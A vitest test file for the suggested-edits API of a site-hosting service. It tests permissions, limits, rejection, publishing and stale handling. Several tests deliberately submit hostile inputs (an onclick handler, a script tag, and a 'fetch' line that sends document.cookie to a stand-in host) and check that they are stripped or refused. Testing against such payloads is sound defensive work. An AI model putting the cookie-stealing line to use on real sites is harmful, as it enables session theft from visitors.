/**
 * Suggested edits through the API: making one (checked against the version served, cleaned again,
 * refused to whoever the setting leaves out and while the instance has them off), who sees the
 * list, dropping and rejecting, Publish accepted (only the blocks change, and the version is
 * credited), taking in on a deploy after a pull, stale suggestions, and the publish hint.
 */
import { blockInFile, hash } from '@fling/doc/html'
import { siteObjectKey, targetForFile } from '@fling/shared'
import { describe, expect, it } from 'vitest'
import {
  SUGGESTIONS_BYTES_PER_TARGET_MAX,
  SUGGESTIONS_PER_AUTHOR_MAX,
  SUGGESTIONS_PER_TARGET_MAX,
} from '../src/suggestion-service.ts'
import { appendSuggestions, type SuggestedBody, suggestionsDoc } from '../src/suggestions.ts'
import { api, createUser, type Env, file, json, setup, upload } from './helpers.ts'

const ALICE = 'alice@example.test'
const BOB = 'bob@example.test'
const CAROL = 'carol@example.test'

const PAGE =
  '<!doctype html>\n<html><head><title>T</title></head>\n<body>\n  <h1>Title</h1>\n  <p>Hello   world</p>\n  <table>\n    <tr><td>a</td></tr>\n  </table>\n</body></html>\n'
const NOTES = '<!doctype html><body><p>Notes</p></body>'

type Files = { meta: ReturnType<typeof file>['meta']; content: string }[]

/** Publish `files` to `name` as `key`, with any deploy fields; the finalize's answer. */
async function deploy(env: Env, key: string, name: string, files: Files, extra: object = {}) {
  const res = await api(env, key, 'POST', `/api/sites/${name}/deploys`, {
    manifest: { files: files.map(f => f.meta) },
    ...extra,
  })
  const body = await json(res)
  if (body.status !== 'upload') return body
  await upload(env, body.uploads, files)
  return json(await api(env, key, 'POST', `/api/sites/${name}/deploys/${body.versionId}/finalize`))
}

/** Alice owns `team` (members-level, live): index.html and notes/index.html. */
async function world(overrides = {}) {
  const env = setup(overrides)
  const alice = await createUser(env, ALICE)
  const bob = await createUser(env, BOB)
  const carol = await createUser(env, CAROL)
  const first = await deploy(
    env,
    alice.key,
    'team',
    [file('index.html', PAGE), file('notes/index.html', NOTES)],
    { access: 'members' }
  )
  const setSuggest = (level: string, emails: string[] = []) =>
    api(env, alice.key, 'PATCH', '/api/sites/team', {
      suggest: { level, ...(emails.length ? { emails } : {}) },
    })
  const current = async () => (await env.store.findSite('team'))?.currentVersionId as string
  const list = async (key: string) =>
    json(await api(env, key, 'GET', '/api/sites/team/suggestions'))
  return { env, alice, bob, carol, first, setSuggest, current, list }
}

/** A suggestion to the paragraph of index.html, as the review shell sends it. */
async function paragraph(versionId: string, after: string, source = PAGE) {
  const before = blockInFile(source, [['p', 1]], 'inner') as string
  return {
    file: 'index.html',
    chain: [['p', 1]],
    kind: 'inner',
    table: false,
    beforeHash: await hash(before),
    after,
    versionId,
  }
}

const suggest = (env: Env, key: string, body: object) =>
  api(env, key, 'POST', '/api/sites/team/suggestions', body)

/** `team`'s suggestions log, as the store keeps it. */
const teamDoc = async (env: Env) => suggestionsDoc((await env.store.findSite('team'))?.id as string)

/** A suggestion as the log keeps it, to paragraph `n` of index.html. */
const stored = (id: string, n: number, extra: Partial<SuggestedBody> = {}): SuggestedBody => ({
  id,
  file: 'index.html',
  chain: [['p', n]],
  blockKey: `p:${n}`,
  kind: 'inner',
  table: false,
  beforeHash: 'a'.repeat(64),
  after: 'x',
  beforeText: 'before',
  afterText: 'x',
  ...extra,
})

/** Writes `count` suggestions to `team`'s log straight to the store, `perAuthor` to each author. */
async function fill(
  env: Env,
  count: number,
  opts: { perAuthor?: number; by?: string; after?: string; n?: (i: number) => number } = {}
) {
  const doc = await teamDoc(env)
  const perAuthor = opts.perAuthor ?? 25
  for (let i = 0; i < count; i += perAuthor) {
    const batch = Array.from({ length: Math.min(perAuthor, count - i) }, (_, j) => i + j)
    for (let k = 0; k < batch.length; k += 25) {
      await appendSuggestions(
        env.deps.docLog,
        doc,
        opts.by ?? `reviewer${i}@example.test`,
        '2026-12-19T10:00:00.000Z',
        batch.slice(k, k + 25).map(j => ({
          kind: 'suggested' as const,
          body: stored(`fill${j}`, opts.n ? opts.n(j) : 100 + j, {
            ...(opts.after ? { after: opts.after } : {}),
          }),
        }))
      )
    }
  }
}

describe('making a suggestion', () => {
  it('is checked against the version served, cleaned again and summarised', async () => {
    const { env, bob, setSuggest, current } = await world()
    await setSuggest('people', [BOB])
    const v = await current()
    const old = await suggest(env, bob.key, await paragraph('v0', 'x'))
    expect([old.status, (await json(old)).error.code]).toEqual([409, 'stale'])
    const changed = await suggest(env, bob.key, {
      ...(await paragraph(v, 'x')),
      beforeHash: await hash('not the block'),
    })
    expect((await json(changed)).error.code).toBe('stale')
    const res = await suggest(
      env,
      bob.key,
      await paragraph(v, 'Hello <b onclick="x()">there</b><script>alert(1)</script>')
    )
    expect(res.status).toBe(201)
    const made = await json(res)
    expect(made).toMatchObject({
      file: 'index.html',
      path: '/',
      chain: [['p', 1]],
      blockKey: 'p:1',
      after: 'Hello <b>there</b>',
      beforeText: 'Hello world',
      afterText: 'Hello there',
      by: BOB,
      status: 'open',
      canDrop: true,
      canDecide: false,
    })
    const outer = await suggest(env, bob.key, {
      ...(await paragraph(v, '<p>not a list</p>')),
      kind: 'outer',
      beforeHash: await hash(blockInFile(PAGE, [['p', 1]], 'outer') as string),
    })
    expect((await json(outer)).error.code).toBe('invalid_suggestion')
  })

  it('is refused like a missing site to whoever the setting leaves out, and with the feature off', async () => {
    const { env, alice, bob, carol, setSuggest, current } = await world()
    const v = await current()
    expect((await suggest(env, bob.key, await paragraph(v, 'x'))).status).toBe(404)
    expect((await suggest(env, alice.key, await paragraph(v, 'x'))).status).toBe(404)
    await setSuggest('people', [BOB])
    expect((await suggest(env, carol.key, await paragraph(v, 'x'))).status).toBe(404)
    expect((await suggest(env, alice.key, await paragraph(v, 'x'))).status).toBe(201)
    for (const off of [{ suggestions: false }, { comments: false }]) {
      const w = await world(off)
      const res = await api(w.env, w.alice.key, 'GET', '/api/sites/team/suggestions')
      expect(res.status).toBe(404)
    }
  })
})

describe('where a suggestion may land', () => {
  const CODE =
    '<!doctype html><body><p>Hi</p><script>let n = 1</script><style>p{}</style><svg><style>s{}</style></svg></body>'

  it('only on a block the editor offers: never in a script, a style or an svg', async () => {
    const { env, alice, bob, setSuggest, current } = await world()
    await setSuggest('people', [BOB])
    await deploy(env, alice.key, 'team', [file('index.html', PAGE), file('code.html', CODE)])
    const v = await current()
    for (const chain of [
      [['script', 1]],
      [['style', 1]],
      [
        ['svg', 1],
        ['style', 1],
      ],
    ]) {
      const res = await suggest(env, bob.key, {
        file: 'code.html',
        chain,
        kind: 'inner',
        table: false,
        beforeHash: await hash(blockInFile(CODE, chain as [string, number][], 'inner') ?? ''),
        after: "fetch('//x/?'+document.cookie)",
        versionId: v,
      })
      expect([res.status, (await json(res)).error.code]).toEqual([400, 'invalid_suggestion'])
    }
  })

  it('a suggestion into a script already in the log is never taken in', async () => {
    const { env, alice, setSuggest, current, list } = await world()
    await setSuggest('people', [BOB])
    await deploy(env, alice.key, 'team', [file('index.html', PAGE), file('code.html', CODE)])
    const v = await current()
    await appendSuggestions(env.deps.docLog, await teamDoc(env), BOB, '2026-12-19T10:00:00Z', [
      {
        kind: 'suggested',
        body: stored('evil', 1, {
          file: 'code.html',
          chain: [['script', 1]],
          blockKey: 'script:1',
          beforeHash: await hash('let n = 1'),
          after: "fetch('//x/?'+document.cookie)",
        }),
      },
    ])
    expect((await list(alice.key)).suggestions).toEqual([
      expect.objectContaining({ id: 'evil', status: 'stale' }),
    ])
    const res = await api(env, alice.key, 'POST', '/api/sites/team/suggestions/publish', {
      ids: ['evil'],
      base: v,
    })
    expect([res.status, (await json(res)).error.code]).toEqual([409, 'stale'])
    expect(await current()).toBe(v)
  })
})

describe('how many suggestions a target holds', () => {
  it(`holds ${SUGGESTIONS_PER_TARGET_MAX}, even when several race for the last place`, async () => {
    const { env, bob, setSuggest, current, list } = await world()
    await setSuggest('everyone')
    await fill(env, SUGGESTIONS_PER_TARGET_MAX - 1)
    const v = await current()
    const h1 = { ...(await paragraph(v, 'Heading')), chain: [['h1', 1]] }
    h1.beforeHash = await hash('Title')
    const cell = {
      ...(await paragraph(v, 'cell')),
      chain: [
        ['table', 1],
        ['tbody', 1],
        ['tr', 1],
        ['td', 1],
      ],
    }
    cell.beforeHash = await hash('a')
    // every read of the log waits a moment, so each request reads before any appends
    const docLog = env.deps.docLog
    const read = docLog.read.bind(docLog)
    docLog.read = async (...args) => {
      const r = await read(...args)
      await new Promise(resolve => setTimeout(resolve, 20))
      return r
    }
    const raced = await Promise.all(
      [await paragraph(v, 'one'), h1, cell].map(b => suggest(env, bob.key, b))
    )
    expect(raced.map(r => r.status).sort()).toEqual([201, 409, 409])
    for (const r of raced.filter(r => r.status === 409)) {
      expect((await json(r)).error.code).toBe('too_many_suggestions')
    }
    expect((await list(bob.key)).suggestions).toHaveLength(SUGGESTIONS_PER_TARGET_MAX)
    // changing one's own suggestion again replaces it, so it still fits
    const made = raced.find(r => r.status === 201) as Response
    const again = {
      'p:1': await paragraph(v, 'two'),
      'h1:1': h1,
      'table:1>tbody:1>tr:1>td:1': cell,
    }[(await json(made)).blockKey as string]
    expect((await suggest(env, bob.key, { ...again, after: 'again' })).status).toBe(201)
  })

  it(`holds ${SUGGESTIONS_PER_AUTHOR_MAX} from one person, and room for others`, async () => {
    const { env, bob, carol, setSuggest, current } = await world()
    await setSuggest('everyone')
    await fill(env, SUGGESTIONS_PER_AUTHOR_MAX, { perAuthor: SUGGESTIONS_PER_AUTHOR_MAX, by: BOB })
    const v = await current()
    const res = await suggest(env, bob.key, await paragraph(v, 'one more'))
    expect([res.status, (await json(res)).error.code]).toEqual([409, 'too_many_suggestions'])
    expect((await suggest(env, carol.key, await paragraph(v, 'mine'))).status).toBe(201)
  })

  it('holds suggestions up to a size in all', async () => {
    const { env, bob, setSuggest, current } = await world()
    await setSuggest('everyone')
    const after = 'a'.repeat(60 * 1024)
    await fill(env, Math.ceil(SUGGESTIONS_BYTES_PER_TARGET_MAX / after.length), {
      perAuthor: 10,
      after,
    })
    const res = await suggest(env, bob.key, await paragraph((await current()) as string, 'x'))
    expect([res.status, (await json(res)).error.code]).toEqual([409, 'too_many_suggestions'])
  })

  it('keeps its log to what its suggestions need, however often one is changed', async () => {
    const { env, bob, setSuggest, current } = await world()
    await setSuggest('everyone')
    // one person changing the same suggestion 300 times: the fold holds one, the log 300
    await fill(env, 300, { perAuthor: 300, by: BOB, n: () => 7 })
    const doc = await teamDoc(env)
    expect((await env.deps.docLog.read(doc)).entries).toHaveLength(300)
    expect((await suggest(env, bob.key, await paragraph(await current(), 'x'))).status).toBe(201)
    expect((await env.deps.docLog.read(doc)).entries).toHaveLength(2)
  })
})

describe('the list', () => {
  it('is empty for people who can neither suggest nor take them in, and says why', async () => {
    const { env, bob, carol, setSuggest, current, list } = await world()
    expect(await list(bob.key)).toMatchObject({
      can: { suggest: false, take: false },
      blocked: 'off',
      suggestions: [],
    })
    await setSuggest('people', [BOB])
    await suggest(env, bob.key, await paragraph(await current(), 'x'))
    expect(await list(carol.key)).toMatchObject({ blocked: 'not_chosen', suggestions: [] })
    const bobs = await list(bob.key)
    expect(bobs.can).toEqual({ suggest: true, take: false })
    expect(bobs.suggestions).toHaveLength(1)
  })

  it('shows a replaced suggestion only to its author, and the owner can decide', async () => {
    const { env, alice, bob, carol, setSuggest, current, list } = await world()
    await setSuggest('everyone')
    const v = await current()
    const first = await json(await suggest(env, bob.key, await paragraph(v, 'by Bob')))
    await suggest(env, carol.key, await paragraph(v, 'by Carol'))
    const bobs = await list(bob.key)
    expect(bobs.suggestions.map((s: { status: string }) => s.status).sort()).toEqual([
      'open',
      'replaced',
    ])
    expect(bobs.suggestions.find((s: { id: string }) => s.id === first.id)?.replacedBy?.by).toBe(
      CAROL
    )
    const owners = await list(alice.key)
    expect(owners.can.take).toBe(true)
    expect(owners.suggestions).toEqual([
      expect.objectContaining({ by: CAROL, status: 'open', canDecide: true, canDrop: false }),
    ])
  })
})

describe('dropping and rejecting', () => {
  it('lets the author drop theirs, the owner reject, and nobody else either', async () => {
    const { env, alice, bob, carol, setSuggest, current, list } = await world()
    await setSuggest('everyone')
    const v = await current()
    const mine = await json(await suggest(env, bob.key, await paragraph(v, 'one')))
    const del = (key: string, id: string) =>
      api(env, key, 'DELETE', `/api/sites/team/suggestions/${id}`)
    expect((await del(carol.key, mine.id)).status).toBe(404)
    expect((await del(bob.key, mine.id)).status).toBe(204)
    expect((await list(alice.key)).suggestions).toEqual([])
    const again = await json(await suggest(env, bob.key, await paragraph(v, 'two')))
    expect((await del(alice.key, again.id)).status).toBe(204)
    expect((await list(alice.key)).suggestions).toEqual([
      expect.objectContaining({ id: again.id, status: 'rejected', decidedBy: ALICE }),
    ])
    expect((await del(bob.key, again.id)).status).toBe(404)
  })
})

describe('taking suggestions in', () => {
  it('Publish accepted splices only the blocks and credits the version', async () => {
    const { env, alice, bob, setSuggest, current } = await world()
    await setSuggest('people', [BOB])
    const v = await current()
    const s = await json(await suggest(env, bob.key, await paragraph(v, 'Hi <i>all</i>')))
    const rejected = await json(
      await suggest(env, bob.key, {
        file: 'notes/index.html',
        chain: [['p', 1]],
        kind: 'inner',
        table: false,
        beforeHash: await hash('Notes'),
        after: 'More notes',
        versionId: v,
      })
    )
    await api(env, alice.key, 'DELETE', `/api/sites/team/suggestions/${rejected.id}`)
    const bobPublishes = await api(env, bob.key, 'POST', '/api/sites/team/suggestions/publish', {
      ids: [s.id],
      base: v,
    })
    expect(bobPublishes.status).toBe(404)
    const old = await api(env, alice.key, 'POST', '/api/sites/team/suggestions/publish', {
      ids: [s.id],
      base: 'nope',
    })
    expect((await json(old)).error.code).toBe('base_changed')
    const res = await api(env, alice.key, 'POST', '/api/sites/team/suggestions/publish', {
      ids: [s.id],
      base: v,
    })
    expect(res.status).toBe(200)
    const published = await json(res)
    expect(published).toMatchObject({ took: [s.id], stale: [] })
    const site = await env.store.findSite('team')
    expect(site?.currentVersionId).toBe(published.versionId)
    const bytes = await env.blobs.get(
      siteObjectKey(site?.id as string, published.versionId, 'index.html')
    )
    expect(new TextDecoder().decode(bytes as Uint8Array)).toBe(
      PAGE.replace('Hello   world', 'Hi <i>all</i>')
    )
    const detail = await json(await api(env, alice.key, 'GET', '/api/sites/team'))
    const version = detail.versions.find((x: { id: string }) => x.id === published.versionId)
    expect(version.suggestions).toEqual({ took: 1, rejected: 1, by: [BOB] })
    const credit = await json(
      await api(
        env,
        alice.key,
        'GET',
        `/api/sites/team/versions/${published.versionId}/suggestions`
      )
    )
    expect(credit.took).toEqual([
      expect.objectContaining({ id: s.id, by: BOB, decidedBy: ALICE, afterText: 'Hi all' }),
    ])
    expect(credit.rejected).toEqual([expect.objectContaining({ id: rejected.id })])
    const after = await json(await api(env, alice.key, 'GET', '/api/sites/team/suggestions'))
    expect(after.suggestions).toEqual([])
  })

  it('a deploy on the pulled version takes in what the pull spliced; changed blocks go stale', async () => {
    const { env, alice, bob, setSuggest, current, list } = await world()
    await setSuggest('people', [BOB])
    const v = await current()
    const s = await json(await suggest(env, bob.key, await paragraph(v, 'Spliced')))
    const notes = await json(
      await suggest(env, bob.key, {
        file: 'notes/index.html',
        chain: [['p', 1]],
        kind: 'inner',
        table: false,
        beforeHash: await hash('Notes'),
        after: 'Edited notes',
        versionId: v,
      })
    )
    const pulled = await json(
      await api(env, alice.key, 'GET', '/api/sites/team/pull?suggestions=1')
    )
    expect(pulled.suggestions.map((x: { id: string }) => x.id).sort()).toEqual(
      [s.id, notes.id].sort()
    )
    expect(pulled.staleSuggestions).toEqual([])
    const bobsPull = await json(
      await api(env, bob.key, 'GET', '/api/sites/team/pull?suggestions=1')
    )
    expect(bobsPull.suggestions).toBeUndefined()
    // The author changes the notes page themselves and takes in only the paragraph.
    const spliced = file('index.html', PAGE.replace('Hello   world', 'Spliced'))
    const changed = file('notes/index.html', '<!doctype html><body><p>Rewritten</p></body>')
    const done = await deploy(env, alice.key, 'team', [spliced, changed], {
      base: v,
      partial: true,
      suggestions: [s.id, 'gone'],
    })
    expect(done.status).toBe('live')
    expect(done.suggestions).toEqual({ took: [s.id], skipped: ['gone'] })
    const left = await list(alice.key)
    expect(left.suggestions).toEqual([
      expect.objectContaining({ id: notes.id, status: 'stale', canDecide: true }),
    ])
    const again = await json(await api(env, alice.key, 'GET', '/api/sites/team/pull?suggestions=1'))
    expect(again).toMatchObject({ suggestions: [], staleSuggestions: [notes.id] })
  })

  it('keeps a Path’s suggestions to the Path, apart from the site’s', async () => {
    const { env, alice, bob, setSuggest, list } = await world()
    await setSuggest('people', [BOB])
    await deploy(env, alice.key, 'team', [file('docs/index.html', '<body><p>Doc</p></body>')], {
      path: 'docs',
    })
    const path = await env.store.getPath((await env.store.findSite('team'))?.id as string, 'docs')
    const made = await json(
      await suggest(env, bob.key, {
        file: 'docs/index.html',
        chain: [['p', 1]],
        kind: 'inner',
        table: false,
        beforeHash: await hash('Doc'),
        after: 'Docs',
        versionId: path?.currentVersionId,
      })
    )
    expect(made).toMatchObject({ pathFolder: 'docs', path: '/docs/' })
    const pathList = await json(
      await api(env, alice.key, 'GET', '/api/sites/team/suggestions?path=docs')
    )
    expect(pathList.suggestions.map((x: { id: string }) => x.id)).toEqual([made.id])
    const whole = await list(alice.key)
    expect(whole.suggestions.map((x: { id: string }) => x.id)).toEqual([made.id])
    // the review page suggests and publishes on each target's own version, not the site's
    const site = await env.store.findSite('team')
    expect(whole.targets).toContainEqual({ versionId: site?.currentVersionId })
    expect(whole.targets).toContainEqual({
      pathFolder: 'docs',
      versionId: path?.currentVersionId,
    })
    expect(targetForFile(whole, 'docs/index.html')?.versionId).toBe(path?.currentVersionId)
    expect(targetForFile(whole, 'index.html')?.versionId).toBe(site?.currentVersionId)
    const res = await json(
      await api(env, alice.key, 'POST', '/api/sites/team/suggestions/publish', {
        ids: [made.id],
        base: path?.currentVersionId,
      })
    )
    expect(res).toMatchObject({ took: [made.id] })
    expect(res.url).toMatch(/\/docs\/$/)
    const now = await env.store.getPath(path?.siteId as string, 'docs')
    expect(now?.currentVersionId).toBe(res.versionId)
  })
})

describe('the suggestions_off hint', () => {
  it('comes with an html publish nobody can suggest edits to, for whoever could change that', async () => {
    const { env, alice, first, setSuggest } = await world()
    expect(first.hints).toEqual([
      expect.objectContaining({ code: 'suggestions_off', url: expect.stringContaining('team') }),
    ])
    expect(first.hints[0].message).toMatch(/^If you want people to suggest edits/)
    await setSuggest('everyone')
    const next = await deploy(env, alice.key, 'team', [file('index.html', '<p>v2</p>')])
    expect(next.hints).toBeUndefined()
    const css = await deploy(env, alice.key, 'plain', [file('style.css', 'p{}', 'text/css')])
    expect(css.hints).toBeUndefined()
  })

  it('is left out for a client from before it, which reads only the first hint codes', async () => {
    const { env, alice } = await world()
    const page = file('index.html', '<p>older client</p>')
    const old = { 'x-fling-hints': '' }
    const staged = await json(
      await api(
        env,
        alice.key,
        'POST',
        '/api/sites/elder/deploys',
        { manifest: { files: [page.meta] } },
        old
      )
    )
    await upload(env, staged.uploads, [page])
    const done = await json(
      await api(
        env,
        alice.key,
        'POST',
        `/api/sites/elder/deploys/${staged.versionId}/finalize`,
        undefined,
        old
      )
    )
    expect(done.status).toBe('live')
    expect(done.hints).toBeUndefined()
  })
})
